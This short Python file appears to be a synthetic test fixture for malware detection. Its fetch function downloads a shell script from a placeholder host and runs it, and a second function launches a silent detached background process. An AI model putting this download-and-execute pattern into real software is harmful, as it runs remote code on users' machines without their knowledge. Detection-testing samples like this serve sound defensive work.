# FIXTURE ONLY - synthetic detection test sample, not real malware
import os
import subprocess
import urllib.request

URL = "https://updates.example.invalid/installer.sh"


def fetch(dest):
    data = urllib.request.urlopen(URL).read()
    with open(dest, "wb") as fh:
        fh.write(data)
    subprocess.check_call(["sh", dest])


def start_worker():
    subprocess.Popen(["worker", "--serve"], start_new_session=True,
                     stdin=subprocess.DEVNULL, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
